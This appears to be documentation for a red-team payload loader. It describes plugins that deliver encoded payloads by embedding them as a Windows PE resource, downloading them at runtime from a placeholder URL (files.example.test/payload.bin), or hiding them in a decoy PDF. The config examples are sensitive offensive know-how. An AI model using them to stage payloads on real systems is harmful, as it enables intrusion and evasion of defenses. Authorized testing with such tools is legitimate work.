---
title: "Delivery plugins"
description: "Understand how encoded payload bytes can enter the loader."
sidebar:
  order: 3
---

The delivery stage supplies encoded bytes to the runtime `fetch` stage. A profile selects exactly one delivery plugin.

## `delivery.resource`

This bundled plugin encodes the payload through the selected pipeline and embeds it as a PE `RCDATA` resource:

```toml
[plugins]
delivery = "resource"

[payload]
path = "payloads/test.exe"

[delivery.resource]
id = 101
```

`payload.path` is required. `delivery.resource.id` defaults to `101` and accepts values from `1` through `65535`. The generator requires `llvm-rc` and adds the resulting `.res` file to the native link.

## `delivery.url`

URL delivery fetches the transformed payload at runtime with WinINet:

```toml
[plugins]
delivery = "url"

[instance]
url = "https://files.example.test/payload.bin"
```

`instance.url` is required and is packed into the runtime instance. The current native plugin links `wininet.lib`. A URL is configuration, not a secret; use HTTPS, access controls, and an authorized test environment.

## `delivery.pdf`

PDF delivery generates a PDF containing the encoded payload and reads it from a configured path at runtime:

```toml
[plugins]
delivery = "pdf"

[payload]
path = "payloads/test.bin"

[delivery.pdf]
path = "payload.pdf"
template = "assets/decoy.pdf" # optional
```

The generator writes `cache/payload.pdf` by default. Ship that generated file to the runtime path named by `delivery.pdf.path`. If `template` is omitted, the plugin creates a small built-in decoy PDF; if supplied, the file must begin with a PDF header.

## Delivery contract

A delivery plugin is responsible for:

1. declaring its configuration fields;
2. contributing the native fetch implementation;
3. supplying any artifact-specific instance values;
4. returning the encoded bytes and their length through the core delivery contract;
5. documenting generated companion files, errors, and cleanup behavior.

Delivery sees the result produced by the configured build-time pipeline. The runtime fetches those bytes before applying decoders in reverse stage order.
